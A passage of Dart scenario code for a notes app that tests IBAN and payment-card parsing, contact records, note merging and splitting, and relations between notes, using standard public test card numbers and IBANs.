    iban: 'GB82 WEST 1234 5698 7654 32',
    bic: null,
    holder: 'Ann',
  );
  accounts.setMine(dinar, false);
  refuseBank('nothing to hold', () => accounts.addBankAccount(anna));
  refuseBank(
    'a holder of two lines',
    () => accounts.addBankAccount(anna, iban: 'DE89', holder: 'Anna\nWeber'),
  );
  refuseBank('no Person', () => accounts.addBankAccount(plain, iban: 'DE89'));
  refuseBank('Mine of no Account', () => accounts.setMine(plain, false));
  accounts.add(held, date: Day(2026, 3, 2), amount: -2500, payee: 'Anna');
  refuseBank('yen once it holds one', () => accounts.setCurrency(held, 'JPY'));
  accounts.setCurrency(held, 'EUR');
  refuseBank('a currency twice', () => accounts.setCurrency(held, 'CHF'));
  refuseBank('a currency it has', () => accounts.setCurrency(giro, 'USD'));
  accounts.setMine(held, true);
  // Values as no app writes them.
  store.append(old, AccountKeys.iban, ' de89 3704 0044 0532 0130 00\n');
  store.append(yen, AccountKeys.mine, 'no');
  bank['refused'] = bankRefused;
  bank['notes'] = {
    for (final id in [...all, held, named])
      id: switch (accounts.byNote(id)) {
        null => null,
        final a => {
          'currency': a.currency,
          'iban': a.iban,
          'ibanValid': a.ibanValid,
          'bic': a.bic,
          'holder': a.holder,
          'mine': a.isMine,
          'maySetCurrency': accounts.maySetCurrency(id),
          'holders': [
            for (final h in accounts.holdersOf(id))
              {'person': h.person.id, 'name': h.name},
          ],
        },
      },
  };
  bank['accounts'] = accounts.accounts();
  bank['allAccounts'] = accounts.allAccounts();
  bank['totals'] = totals(accounts.allAccounts());
  bank['heldBy'] = [
    for (final a in accounts.accountsHeldBy(anna))
      {'note': a.note.id, 'iban': a.account.iban},
  ];
  bank['search'] = {
    for (final query in [
      'DE89 3704 0044 0532 0130 00',
      'de89370400440532013000',
      'gb82 west',
      '0532 0130',
      'DE88370400440532013000',
      'DE89 37040044',
    ])
      query: [for (final n in Search(store).notes(query)) n.id],
  };
  bank['ibans'] = [
    for (final typed in [
      'DE89 3704 0044 0532 0130 00',
      'de89370400440532013000',
      'DE88 3704 0044 0532 0130 00',
      'GB82 WEST 1234 5698 7654 32',
      'NO9386011117947',
      ' de89\u00a03704\u20030044\t0532 0130 00 ',
      'DE89 3704 0044 0532 0130 0é',
      'DE89 3704 0044 0532 0130 0\u{1F600}',
      'ｄｅ89 3704',
      '89DE 3704 0044 0532 0130 00',
      'DE89',
      '',
    ])
      {
        'typed': typed,
        'compact': AccountIbans.compact(typed),
        'grouped': AccountIbans.grouped(typed),
        'valid': AccountIbans.isValid(typed),
      },
  ];
  // Payment cards kept in an Account (obf-1379, ADR 0093): the number,
  // expiry, name on the card and code, the number masked, checked by
  // Luhn and found by its last four digits only.
  final card = <String, Object?>{};
  _accountsReads['card'] = card;
  final cardRefused = <String>[];
  void refuseCard(String what, void Function() body) {
    try {
      body();
    } on ArgumentError {
      cardRefused.add(what);
    } on StateError {
      cardRefused.add(what);
    }
  }

  void setCard(
    String id, {
    String? number,
    String? expiry,
    String? nameOnCard,
    String? code,
  }) => accounts.setCard(
    id,
    number: number,
    expiry: expiry,
    nameOnCard: nameOnCard,
    code: code,
  );
  final visa = accounts.addCard(
    ' Visa ',
    'EUR',
    number: '4111 1111 1111 1111',
    expiry: '05/27',
    nameOnCard: ' ADA LOVELACE ',
    code: ' 737 ',
  );
  final nameless = accounts.addCard('', 'USD', number: '4012-8888-8888-1881');
  setCard(
    giro,
    number: '5555 5555 5555 4444',
    expiry: '2025-12',
    nameOnCard: 'Ann',
    code: '8642',
  );
  setCard(
    visa,
    number: '4111 1111 1111 1112',
    expiry: '5/2027',
    nameOnCard: 'ADA LOVELACE',
  );
  refuseCard(
    'nothing to name it by',
    () => accounts.addCard(' ', 'EUR', code: '123'),
  );
  refuseCard('no currency code', () => accounts.addCard('Visa', 'eur'));
  refuseCard(
    'a number too short',
    () => setCard(giro, number: '4111 1111 111'),
  );
  refuseCard(
    'a number with a letter',
    () => setCard(giro, number: '4111 1111 1111 111O'),
  );
  refuseCard('a month 13', () => setCard(giro, expiry: '13/27'));
  refuseCard('a name of two lines', () => setCard(giro, nameOnCard: 'Ann\nB'));
  refuseCard('a code of two lines', () => setCard(giro, code: '1\n2'));
  refuseCard('no Account', () => setCard(plain, number: '4111 1111 1111 1111'));
  // Values as no app writes them.
  store.append(yen, AccountKeys.cardNumber, ' 4111 1111 1111 1111 ');
  store.append(dinar, AccountKeys.cardNumber, '4111');
  store.append(dinar, AccountKeys.cardExpiry, '2027-13');
  store.append(old, AccountKeys.cardExpiry, ' 2027-05 ');
  store.append(plain, AccountKeys.cardNumber, '4111111111111111');
  card['refused'] = cardRefused;
  card['notes'] = {
    for (final id in [...all, visa, nameless])
      id: switch (accounts.byNote(id)) {
        null => null,
        final a => {
          'text': notes.byId(id)?.text,
          'mine': a.isMine,
          'mayChangeCard': accounts.mayChangeCard(id),
          'card': switch (a.card) {
            null => null,
            final c => {
              'number': c.number,
              'lastFour': c.lastFour,
              'masked': c.masked,
              'luhnValid': c.luhnValid,
              'expiry': c.expiry,
              'expired': [
                for (final day in [
                  Day(2026, 3, 1),
                  Day(2027, 5, 31),
                  Day(2027, 6, 1),
                ])
                  c.isExpired(day),
              ],
              'nameOnCard': c.nameOnCard,
              'code': c.code,
            },
          },
        },
      },
  };
  card['accounts'] = accounts.accounts();
  card['search'] = {
    for (final query in [
      '1112',
      '4444',
      '1881',
      '1111',
      '4111111111111112',
      '4111 1111 1111 1112',
      '\u2022\u2022\u2022\u2022 1881',
      '737',
      '8642',
      'ADA LOVELACE',
    ])
      query: [for (final n in Search(store).notes(query)) n.id],
  };
  card['numbers'] = [
    for (final typed in [
      '4111 1111 1111 1111',
      '4111-1111-1111-1112',
      '4012888888881881',
      '5555 5555 5555 4444',
      '3782 822463 10005',
      '411111111111',
      '4111111111111111111',
      '4111 1111 111',
      '41111111111111111111',
      '4111 1111 1111 111O',
      '\uff14\uff11\uff11\uff11 1111 1111 1111',
      '\u0664\u0661\u0661\u0661 1111 1111 1111',
      '4111\u00a01111\u20031111\t1111',
      '4111.1111.1111.1111',
      '4111 1111 1111 1111 \u{1F600}',
      '-',
      '',
    ])
      {
        'typed': typed,
        'number': AccountCards.numberOf(typed),
        'luhnValid': AccountCards.isLuhnValid(typed),
        'lastFour': switch (AccountCards.numberOf(typed)) {
          final n? => AccountCards.lastFour(n),
          null => null,
        },
        'masked': switch (AccountCards.numberOf(typed)) {
          final n? => AccountCards.masked(n),
          null => null,
        },
        'grouped': switch (AccountCards.numberOf(typed)) {
          final n? => AccountCards.grouped(n),
          null => null,
        },
      },
  ];
  card['expiries'] = [
    for (final typed in [
      '05/27',
      ' 5 / 27 ',
      '5/2027',
      '12/2030',
      '2027-05',
      ' 2027-05 ',
      '2027-5',
      '13/27',
      '00/27',
      '2027-13',
      '05/7',
      '05/027',
      '005/27',
      '05-27',
      '1/1/27',
      'May 2027',
      '\uff10\uff15/27',
      '05/\u{1F600}',
      '\u{1F600}27-05',
      '',
    ])
      {
        'typed': typed,
        'expiry': AccountCards.expiryOf(typed),
        'shown': AccountCards.shownExpiry(typed),
        'expired': [
          for (final day in [
            Day(2026, 12, 31),
            Day(2027, 5, 31),
            Day(2027, 6, 1),
          ])
            AccountCards.isExpired(typed, day),
        ],
      },
  ];
}

/// What the `persons` scenario read after each of its steps (obf-1241).
final _personsReads = <String, Object?>{};

/// The `persons` scenario (obf-1241).
void _persons(Store store) {
  final notes = Notes(store);
  final persons = PersonNotes(store);
  final anna = notes.capture('Anna Schmidt\nMet at the yoga class').id;
  final ben = notes.capture('Ben').id;
  final plain = notes.capture('Call Anna about the yoga class').id;
  final steps = <Map<String, Object?>>[];
  _personsReads['steps'] = steps;
  Object? birthday(Birthday? b) =>
      b == null ? null : {'year': b.year, 'month': b.month, 'day': b.day};
  void step(String name) => steps.add({
    'step': name,
    'notes': {
      for (final id in [anna, ben, plain])
        id: {
          'kind': NoteKinds(store).of(id).name,
          'mayMake': persons.mayMake(id),
          'mayChange': persons.mayChange(id),
          'offersPeopleArea': persons.offersPeopleArea(id),
          'place': store.current(id, NoteKeys.place),
          'person': switch (persons.byNote(id)) {
            null => null,
            final p => {
              'prefix': p.prefix,
              'givenName': p.givenName,
              'middleName': p.middleName,
              'familyName': p.familyName,
              'suffix': p.suffix,
              'birthday': birthday(p.birthday),
              'birthdayValue': p.birthday?.value,
              'phones': [for (final x in p.phones) x.toJson()],
              'emails': [for (final x in p.emails) x.toJson()],
              'addresses': [for (final x in p.addresses) x.toJson()],
              'company': p.company,
              'role': p.role,
              'website': p.website,
              'photo': p.photo,
              'searchTexts': p.searchTexts,
            },
          },
        },
    },
    // The birthday Routines (obf-1243), trashed or not, by id.
    'routines': {
      for (final MapEntry(key: id, value: f)
          in store.currentFieldsOfType(RoutineKeys.typeRoutine).entries)
        if (f[RoutineKeys.note] == anna || f[RoutineKeys.note] == ben)
          id: {
            'note': f[RoutineKeys.note],
            'start': f[RoutineKeys.start],
            'times': f[RoutineKeys.times],
            'rule': f[RoutineKeys.rule],
            'birthday': f[RoutineKeys.birthday],
            'trashed': f[RoutineKeys.trashed] != null,
          },
    },
    'birthdayRoutines': {
      for (final id in [anna, ben])
        id: [for (final r in persons.birthdayRoutines(id)) r.id],
    },
  });
  final refused = <String>[];
  _personsReads['refused'] = refused;
  void refuse(String what, void Function() body) {
    try {
      body();
    } on ArgumentError {
      refused.add(what);
    }
  }

  step('captured');
  persons.make(anna);
  step('anna made');
  persons
    ..setText(anna, PersonKeys.prefix, ' Dr. ')
    ..setText(anna, PersonKeys.givenName, 'Anna')
    ..setText(anna, PersonKeys.middleName, 'Maria')
    ..setText(anna, PersonKeys.familyName, 'Schmidt')
    ..setText(anna, PersonKeys.suffix, '')
    ..setText(anna, PersonKeys.company, 'Rosengarten GmbH')
    ..setText(anna, PersonKeys.role, 'Gärtnerin')
    ..setText(anna, PersonKeys.website, 'https://rosengarten.example')
    ..setBirthday(anna, const Birthday(year: 1980, month: 5, day: 3))
    ..setPhones(anna, const [
      PersonPhone(label: ' mobile ', number: '+49 171 5550123 '),
      PersonPhone(number: '030 1234'),
      PersonPhone(label: 'mobile', number: '+49 171 5550123'),
      PersonPhone(label: 'fax', number: '  '),
    ])
    ..setEmails(anna, const [
      PersonEmail(label: 'work', address: 'anna@rosengarten.example'),
      PersonEmail(
        label: 'say "hi" \\',
        address: 'anna.\u201chome\u201d@example.org',
      ),
      PersonEmail(label: 'old', address: ' '),
    ])
    ..setAddresses(anna, const [
      PersonAddress(
        label: 'home',
        street: ' Lindenweg 4 \n \nc/o Meier',
        postalCode: '10115',
        locality: 'Berlin',
        country: 'DE',
      ),
      PersonAddress(label: 'empty'),
    ]);
  step('anna set');
  persons.setText(anna, PersonKeys.givenName, 'Anna');
  persons.setPhones(anna, [for (final p in persons.byNote(anna)!.phones) p]);
  step('anna set again');
  persons.make(ben);
  persons.setBirthday(ben, const Birthday(month: 2, day: 29));
  step('ben made');
  persons.makePeopleArea('People', noteId: anna);
  _personsReads['area'] = {
    for (final area in Places(store).areas()) area.name: {'icon': area.icon},
  };
  step('area made');
  refuse('field', () => persons.setText(anna, PersonKeys.photo, 'x'));
  refuse(
    'two lines',
    () => persons.setPhones(anna, const [PersonPhone(number: '1\n2')]),
  );
  refuse(
    'no day',
    () => persons.setBirthday(anna, const Birthday(month: 2, day: 30)),
  );
  refuse('photo', () => persons.setPhoto(anna, 'abc'));
  store.append(ben, PersonKeys.phones, 'not json');
  store.append(ben, PersonKeys.emails, '{"address":"ben@example.org"}');
  store.append(
    ben,
    PersonKeys.addresses,
    '[1,{"locality":"Hamburg","postal_code":20095,"x":true},{"label":"x"}]',
  );
  store.append(ben, PersonKeys.birthday, '1981-02-29');
  step('ben as no app writes');
  store.append(ben, PersonKeys.birthday, '--13-01');
  step('ben no month');
  store.append(ben, PersonKeys.birthday, '--02-29');
  persons.toPlain(ben);
  step('ben plain');
  persons.make(ben);
  step('ben made again');
  // The birthday Routine (obf-1243): deleted, it stays deleted until the
  // birthday changes; moved, it keeps the times the user gave it.
  final routines = Routines(store);
  final annas = persons.birthdayRoutines(anna).single.id;
  routines.trash(annas);
  step('anna routine trashed');
  persons.setBirthday(anna, const Birthday(year: 1980, month: 5, day: 3));
  step('anna same birthday');
  persons.setBirthday(anna, const Birthday(year: 1980, month: 6, day: 14));
  step('anna birthday changed');
  final moved = persons.birthdayRoutines(anna).single;
  routines.reschedule(
    moved.id,
    PersonNotes.birthdaySchedule(
      const Birthday(month: 6, day: 14),
      moved.schedule.start.year,
      times: [ClockTime(9, 0)],
    ),
  );
  step('anna routine timed');
  persons.setBirthday(anna, const Birthday(month: 7, day: 1));
  step('anna birthday without year');
  persons.setBirthday(anna, null);
  step('anna birthday taken off');
  final bens = persons.birthdayRoutines(ben).single;
  _personsReads['benOccurrences'] = [
    for (final o in bens.between(Day(2027, 1, 1), Day(2028, 12, 31))) o.key,
  ];
  _personsReads['mayMerge'] = {
    'anna into ben': notes.mayMergeInto(anna, ben),
    'ben into anna': notes.mayMergeInto(ben, anna),
    'plain into anna': notes.mayMergeInto(plain, anna),
    'kindMerges': notes.kindMerges(anna),
  };
  final search = Search(store);
  _personsReads['search'] = {
    for (final query in [
      'rosengarten',
      '5550123',
      'anna@rosengarten',
      'maria',
      'gärtnerin',
      'lindenweg',
      'hamburg',
    ])
      query: [for (final n in search.notes(query)) n.id],
  };
  // "Met with …" (obf-1244): a Tally of meeting Anna, holding "met" to
  // her; "Carla" made a Person for it, with a Tally of meeting her;
  // refused: a Plain Note and a name without words.
  final tallies = Tallies(store);
  final metAnna = tallies.makeMetWithPerson(
    anna,
    prefix: 'Met with',
    check: 'Met',
  );
  final carla = persons.add(' Carla ');
  final metCarla = tallies.makeMetWithPerson(
    carla,
    prefix: 'Treffen mit ',
    check: 'Getroffen',
  );
  refuse(
    'met plain',
    () => tallies.makeMetWithPerson(plain, prefix: 'Met with', check: 'Met'),
  );
  refuse('no name', () => persons.add('  '));
  _personsReads['metWith'] = {
    'carla': {
      'kind': NoteKinds(store).of(carla).name,
      'text': notes.byId(carla)?.text,
      'unsorted': notes.byId(carla)?.isUnsorted,
    },
    'tallies': {
      for (final id in [metAnna, metCarla])
        id: {
          'text': notes.byId(id)?.text,
          'fields': [
            for (final f in tallies.byNote(id)!.fields) [f.name, f.check],
          ],
          'relations': [
            for (final r in Relations(store).heldBy(id))
              {'kind': r.kind, 'note': r.note, 'target': r.target},
          ],
        },
    },
  };
}

/// What the `person-join` scenario read at each of its points
/// (obf-1281).
final _personJoinReads = <String, Object?>{};

/// The `person-join` scenario (obf-1281).
void _personJoin(Store store) {
  final notes = Notes(store);
  final persons = PersonNotes(store);
  final join = PersonJoin(store);
  final relations = Relations(store);
  String person(String text) {
    final id = notes.capture(text).id;
    persons.make(id);
    return id;
  }

  final anna = person('Anna Schmidt\nYoga #friends');
  final anni = person('Anni\nNeighbour #Street');
  persons
    ..setText(anna, PersonKeys.givenName, 'Anna')
    ..setText(anni, PersonKeys.givenName, 'Anna')
    ..setText(anni, PersonKeys.familyName, 'Schmidt')
    ..setText(anna, PersonKeys.company, 'Rosengarten')
    ..setText(anni, PersonKeys.company, 'Gartenbau')
    ..setPhones(anna, const [PersonPhone(label: 'mobile', number: '0171 1')])
    ..setPhones(anni, const [
      PersonPhone(number: '01711'),
      PersonPhone(label: 'work', number: '030 2'),
    ])
    ..setEmails(anni, const [PersonEmail(address: 'Anni@Example.org')])
    ..setAddresses(anni, const [
      PersonAddress(label: 'home', street: 'Rosenweg 1', locality: 'Berlin'),
    ])
    ..setBirthday(anni, const Birthday(month: 5, day: 3));
  final call = Routines(store).spawn(anni, Schedule(start: Day(2026, 3, 1)));
  final tally = notes.capture('Coffee').id;
  relations.relate(tally, anni, RelationKinds.met);
  final book = notes.capture('Book').id;
  relations.relate(anni, book, RelationKinds.related);
  relations.relate(anna, anni, RelationKinds.related);
  final linking = notes.capture('See').id;
  notes.setFormat(linking, TextFormats.markdown);
  notes.edit(linking, 'See [her](oldbrainfix://note/$anni)');
  final plain = notes.capture('Anna').id;

  Object? state(List<String> ids) => {
    for (final id in ids)
      id: {
        'text': notes.byId(id)?.text,
        'trashed': notes.byId(id)?.isTrashed,
        'person': switch (persons.byNote(id)) {
          null => null,
          final p => {
            'givenName': p.givenName,
            'familyName': p.familyName,
            'company': p.company,
            'birthday': p.birthday?.value,
            'phones': [for (final x in p.phones) x.toJson()],
            'emails': [for (final x in p.emails) x.toJson()],
            'addresses': [for (final x in p.addresses) x.toJson()],
          },
        },
        'relations': [
          for (final r in relations.heldBy(id))
            {'id': r.id, 'kind': r.kind, 'target': r.target},
        ],
        'birthdayRoutines': [
          for (final r in persons.birthdayRoutines(id)) r.id,
        ],
      },
    'call': store.current(call.id, RoutineKeys.note),
    'tally': [for (final r in relations.heldBy(tally)) r.target],
    'linking': notes.byId(linking)?.text,
  };

  _personJoinReads['mayJoin'] = {
    'pair': join.mayJoin(anna, anni),
    'self': join.mayJoin(anna, anna),
    'plain': join.mayJoin(anna, plain),
  };
  _personJoinReads['differences'] = [
    for (final d in join.differences(anna, anni))
      {
        'field': d.field,
        'left': d.left,
        'right': d.right,
        'offersBoth': d.offersBoth,
      },
  ];
  final done = join.join(
    anna,
    anni,
    picks: {
      JoinFields.name: JoinPick.both,
      JoinFields.description: JoinPick.left,
      PersonKeys.company: JoinPick.right,
    },
  );
  _personJoinReads['done'] = {
    'keep': done.keep,
    'gone': done.gone,
    'writes': [
      for (final w in done.writes)
        {
          'entity': w.entity,
          'field': w.field,
          'before': w.before,
          'after': w.after,
        },
    ],
    'birthdayChanged': done.birthdayChanged,
    'birthdayBefore': done.birthdayBefore,
  };
  _personJoinReads['joined'] = state([anna, anni]);
  _personJoinReads['mayUndo'] = join.mayUndo(done);
  join.undo(done);
  _personJoinReads['undone'] = state([anna, anni]);
  _personJoinReads['mayUndoAgain'] = join.mayUndo(done);
  final copy = person('Anna Schmidt\nYoga #friends');
  persons
    ..setText(copy, PersonKeys.givenName, 'Anna')
    ..setText(copy, PersonKeys.company, 'Rosengarten');
  _personJoinReads['copyDifferences'] = join.differences(anna, copy).length;
  join.join(anna, copy);
  _personJoinReads['copied'] = state([anna, copy]);
}

/// What the `merge-kinds` scenario read after each of its steps
/// (obf-1236).
final _mergeKindsReads = <String, Object?>{};

/// The `merge-kinds` scenario (obf-1236).
void _mergeKinds(Store store) {
  final notes = Notes(store);
  final checklists = Checklists(store);
  final shopping = ShoppingLists(store);
  final logins = Logins(store);
  final home = Places(store).addArea('Home').id;
  String list(String text, {bool shop = false}) {
    final id = notes.capture(text, place: home).id;
    if (shop) {
      shopping.make(id);
    } else {
      checklists.make(id);
    }
    return id;
  }

  String login(String text) {
    final id = notes.capture(text).id;
    logins.make(id);
    return id;
  }

  final plain = notes.capture('Plain').id;
  final code = notes.capture('fn main() {}', format: TextFormats.code).id;
  final packing = list('Packing\nSocks\nShirts\n  Blue');
  final more = list('More\nTent\n  Pegs\n✓ Lamp');
  final groceries = list('Groceries\nMilk\nBread\nCheese', shop: true);
  final market = list('Market\nmilk \nEggs\nBREAD\ncheese', shop: true);
  final bank = login('Bank\nuser: Ann\nhttps://www.bank.example/login');
  final same = login('Bank again\nuser:  ann \nhttps://bank.EXAMPLE/');
  final stranger = login('Bank\nuser: ben\nhttps://bank.example');
  final reps = notes.capture('Push-ups').id;
  Tallies(store).addField(reps, name: 'Reps');
  final sport = notes.capture('Sport').id;
  Sessions(store)
      .make(sport, pool: [reps], count: 1, rule: SessionRule.rolling);
  final named = {
    'plain': plain,
    'code': code,
    'packing': packing,
    'more': more,
    'groceries': groceries,
    'market': market,
    'bank': bank,
    'same': same,
    'stranger': stranger,
    'reps': reps,
    'sport': sport,
  };
  _mergeKindsReads['mayMerge'] = {
    for (final a in named.entries)
      a.key: {
        for (final b in named.entries)
          if (a.key != b.key) b.key: notes.mayMergeInto(a.value, b.value),
      },
  };
  _mergeKindsReads['kindMerges'] = {
    for (final e in named.entries) e.key: notes.kindMerges(e.value),
  };
  final steps = <Map<String, Object?>>[];
  _mergeKindsReads['steps'] = steps;
  void step(String name) => steps.add({
    'step': name,
    'lists': {
      for (final id in [packing, more])
        id: [
          for (final l in checklists.byNote(id)?.lines ?? const <Line>[])
            '${l.inGroup ? '  ' : ''}${l.text}${l.checked ? ' ✓' : ''}',
        ],
    },
    'lines': {
      for (final id in store.entitiesOfType(ChecklistKeys.typeLine))
        id: switch (store.currentFields(id)) {
          final f => {
            'text': StoredText.read(f[ChecklistKeys.text]).text,
            'note': f[ChecklistKeys.note],
            'order': f[ChecklistKeys.order],
            'from': f[ChecklistKeys.from],
            'checked': f[ChecklistKeys.checked] != null,
            'indent': f[ChecklistKeys.indent] == 'true',
            'reappear': f[ShoppingKeys.reappear],
          },
        },
    },
  });

  step('made');
  final bought = shopping.byNote(groceries, _europe)!.lines;
  // A time set, as a new Line is Once (obf-1356): they stay struck.
  for (final line in [
    bought[0],
    bought[2],
    shopping.byNote(market, _europe)!.lines[3],
  ]) {
    shopping.setReappear(line.id, Reappear.after(1, ReappearUnit.week));
    shopping.check(line.id, _europe);
  }
  notes.merge(more, packing);
  step('checklist merged');
  notes.merge(market, groceries);
  step('shopping list merged');
  checklists.add(more, 'Added later');
  notes.undoMerge(more);
  step('checklist undone');
  notes.undoMerge(market);
  step('shopping list undone');
  final c = list('C\nSea');
  final b = list('B\nBee');
  final a = list('A\nAy');
  notes.merge(a, b);
  notes.merge(b, c);
  step('chained');
  notes.undoMerge(b);
  step('middle undone');
  notes.undoMerge(a);
  step('first undone');
  notes.mergeAll([a, b], c);
  step('merged at once');
  notes.undoMergeAll([a, b]);
  step('undone at once');
  // A Plain Note into a list gives its lines as Lines (obf-1350).
  final trip = notes.capture('Trip\n\n  Torch \nmilk').id;
  notes.merge(trip, packing);
  step('plain note merged');
  notes.undoMerge(trip);
  step('plain note undone');
  final buy = notes.capture('Eggs\nmilk').id;
  notes.merge(buy, groceries);
  step('plain note into a shopping list');
  // A Checklist and a Shopping List into each other (obf-1351).
  final party = list('Party\nSnacks\n  Chips\nCups');
  checklists.check(checklists.byNote(party)!.lines.last.id);
  notes.merge(party, groceries);
  step('checklist into a shopping list');
  notes.undoMerge(party);
  step('checklist back');
  final stall = list('Stall\nApples\nPears', shop: true);
  notes.merge(stall, packing);
  step('shopping list into a checklist');
  notes.undoMerge(stall);
  step('shopping list back');

  final note = notes.capture('Notes').id;
  final rust = notes.amend(note, 'let x = 1;').id;
  final words = notes.amend(note, 'Some **words**').id;
  final python = notes.capture('print(1)').id;
  notes.merge(python, note);
  notes.setFormat(rust, TextFormats.code);
  notes.setCodeLanguage(rust, 'source.rust');
  notes.setFormat(python, TextFormats.code);
  notes.setCodeLanguage(python, 'source.python');
  notes.setFormat(words, TextFormats.markdown);
  _mergeKindsReads['sections'] = [
    for (final s in notes.sections(note))
      {
        'id': s.id,
        'text': s.text,
        'textFormat': s.textFormat,
        'codeLanguage': s.codeLanguage,
      },
  ];

  final splits = <Map<String, Object?>>[];
  _mergeKindsReads['splits'] = splits;
  void split(String id, int start, int end) {
    final made = notes.splitToOwnNote(id, start, end);
    splits.add({
      'from': id,
      'made': {
        'id': made.id,
        'text': made.text,
        'shown': made.shownText,
        'textFormat': made.textFormat,
        'codeLanguage': made.codeLanguage,
        'place': made.place,
        'hidden': store.isMarkedHiddenFromAi(made.id),
      },
      'left': notes.section(id)?.text ?? notes.byId(id)?.text,
    });
  }

  final calls = notes.capture(
    'Shopping\nMilk\nEggs\n\nCall Mum\n\nBread',
    place: home,
  );
  final call = calls.text.indexOf('Call');
  split(calls.id, call, call + 8);
  final tasks = notes.capture(
    'Tâsks 🧠 ☐ first\n\n- ☐ Paint\n- ☐ Fix door\n\nDone',
    format: TextFormats.markdown,
  );
  Boxes(store).tick(tasks.id, tasks.boxes.last.id, BoxState.done);
  split(tasks.id, tasks.text.indexOf('- '), tasks.text.indexOf('\n\nDone'));
  final project = notes.capture('Project', place: home).id;
  final fns = notes.amend(project, 'fn a() {}\n\nfn b() {}').id;
  notes.setFormat(fns, TextFormats.code);
  notes.setCodeLanguage(fns, 'source.rust');
  final code2 = notes.section(fns)!.text;
  split(fns, code2.indexOf('fn b'), code2.length);
  final tail = notes.capture('Merged in\nTail').id;
  notes.merge(tail, project);
  split(tail, 0, 9);
  final secret = notes.capture('Secret\nPin 1234');
  store.setHiddenFromAi(secret.id, true);
  split(secret.id, 7, secret.text.length);
}

/// What the `place-merge` scenario read after each of its steps.
final _placeMergeReads = <Map<String, Object>>[];

/// Each merge of the `place-merge` scenario: the place gone, the one kept.
final _placeMergeDone = <List<String>>[];

/// The Area the `place-merge` scenario takes as locked.
String? _placeMergeLocked;

/// The places of one name Grooming finds in [store] (obf-1221), the Area
/// of [_placeMergeLocked] taken as locked, nothing closed.
List<Object> _sameNamesOf(Store store) => [
  for (final group
      in Grooming(store)
              .search(wallClock: _europe, locked: {?_placeMergeLocked}) ??
          (throw StateError('stopped')))
    if (group case SameName(
      :final keep,
      :final other,
      :final areaId,
      :final name,
      :final mergeable,
    ))
      {
        'keep': keep,
        'other': other,
        'area': areaId,
        'name': name,
        'mergeable': mergeable,
      },
];

/// What the `grooming` scenario read after each of its steps.
final _groomingReads = <Map<String, Object>>[];

/// The Notes each Do it of the `grooming` scenario moved to the Trash or
/// merged, and the places it deleted.
final _groomingDone = <List<String>>[];

/// The ticked sections of Grooming as the `grooming` scenario's store
/// keeps them (obf-1271).
String? _groomingSetting;

/// The Area the `grooming` scenario takes as locked.
String? _groomingLocked;

/// The groups Grooming finds in [store] (obf-1209), the Area of
/// [_groomingLocked] taken as locked, nothing closed.
List<Object> _groomingOf(
  Store store, {
  Set<GroomingSection> shown = const {...GroomingSection.values},
}) => [
  for (final group
      in Grooming(store).search(
            wallClock: _europe,
            locked: {?_groomingLocked},
            shown: shown,
          ) ??
          (throw StateError('stopped')))
    switch (group) {
      Duplicates(:final keep, :final notes) => {
        'kind': 'duplicates',
        'keep': keep,
        'notes': [for (final note in notes) note.id],
      },
      Junk(:final kind, :final notes) => {
        'kind': 'junk',
        'junk': kind.name,
        'notes': [for (final note in notes) note.id],
      },
      ImportArea(:final areaId, :final name, :final count, :final since) => {
        'kind': 'importArea',
        'area': areaId,
        'name': name,
        'count': count,
        'since': since.toIso8601String(),
      },
      OlderVersions(:final why, :final keep, :final notes) => {
        'kind': 'olderVersions',
        'why': why.name,
        'keep': keep,
        'notes': [for (final note in notes) note.id],
      },
      OneSubject(:final why, :final keep, :final notes) => {
        'kind': 'oneSubject',
        'why': why.name,
        'keep': keep,
        'notes': [for (final note in notes) note.id],
      },
      SameName(:final keep, :final other) => {
        'kind': 'sameName',
        'keep': keep,
        'other': other,
      },
      SamePerson(:final keep, :final notes) => {
        'kind': 'samePerson',
        'keep': keep,
        'notes': [for (final note in notes) note.id],
      },
      EmptyPlaces(:final places) => {'kind': 'emptyPlaces', 'places': places},
    },
];

/// What the `relations` scenario read after each of its steps
/// (obf-1237).
final _relationReads = <Map<String, Object>>[];

/// The ids of the `relations` scenario its later reads name.
final _relationIds = <String, String>{};

/// The Notes of the `relations` scenario each read asks about.
final _relationWatched = <String>[];

/// The `relations` scenario (obf-1237).
void _relationsScenario(Store store) {
  final places = Places(store);
  final notes = Notes(store);
  final relations = Relations(store);
  final health = places.addArea('Health').id;
  final back = places.addTopic(health, 'Back').id;
  final family = store.share(places.addArea('Family').id);
  final ben = deviceIdFromKey(SigningKey.fromSeed(_restoredSeed).publicKey);
  store.invite(family, ben, role: AreaRole.member, profile: ben);
  final trip = notes.capture('Trip to Rome').id;
  final day1 = notes.capture('Day one: Colosseum').id;
  final day2 = notes.capture('Day two: Vatican').id;
  final anna = notes.capture('Anna').id;
  final physio = notes.capture('Physio exercises', place: back).id;
  final milk = notes.capture('Milk', place: family).id;
  final later = notes.capture('Trip notes, later').id;
  _relationIds
    ..clear()
    ..addAll({'health': health, 'trip': trip, 'milk': milk});
  _relationWatched
    ..clear()
    ..addAll([trip, day1, day2, anna, physio, milk, later, 'note:gone']);
  void read() => _relationReads.add({
    'entries': store.allEntries().length,
    ..._relationsOf(store),
  });
  void refused(void Function() body) {
    try {
      body();
    } on ArgumentError {
      return;
    }
    throw StateError('a Relation was not refused');
  }

  read();
  relations.relate(day1, trip, RelationKinds.partOf);
  relations.relate(day2, trip, RelationKinds.partOf);
  relations.relate(day2, day1, RelationKinds.follows);
  relations.relate(
    anna,
    trip,
    RelationKinds.met,
    note: 'At the station "Termini", ünïcode\nand a second line',
  );
  relations.relate(physio, anna, RelationKinds.about);
  final toMilk = relations.relate(trip, milk, RelationKinds.related);
  read();
  refused(() => relations.relate(day1, trip, RelationKinds.partOf));
  refused(() => relations.relate(trip, trip, RelationKinds.related));
  refused(() => relations.relate(trip, 'note:gone', RelationKinds.related));
  refused(() => relations.relate(trip, anna, 'related'));
  refused(() => relations.relate(trip, anna, 'axt.1related'));
  refused(
    () => relations.relate(
      trip,
      anna,
      RelationKinds.related,
      note: 'ü' * (RelationKeys.maxNoteBytes ~/ 2 + 1),
    ),
  );
  store.append(
    trip,
    RelationKeys.of('unknown'),
    '{"kind":"org.example.pet","note":"","target":"$anna","x":1}',
  );
  store.append(trip, RelationKeys.of('nojson'), 'not json');
  store.append(
    trip,
    RelationKeys.of('area'),
    '{"kind":"axt.related","note":"","target":"$health"}',
  );
  store.append(
    anna,
    RelationKeys.of('itself'),
    '{"kind":"axt.related","note":"","target":"$anna"}',
  );
  store.append(
    anna,
    RelationKeys.of('number'),
    '{"kind":"axt.related","note":7,"target":"$day2"}',
  );
  read();
  relations.remove(trip, toMilk);
  read();
  notes.trash(day1);
  read();
  notes.restore(day1);
  read();
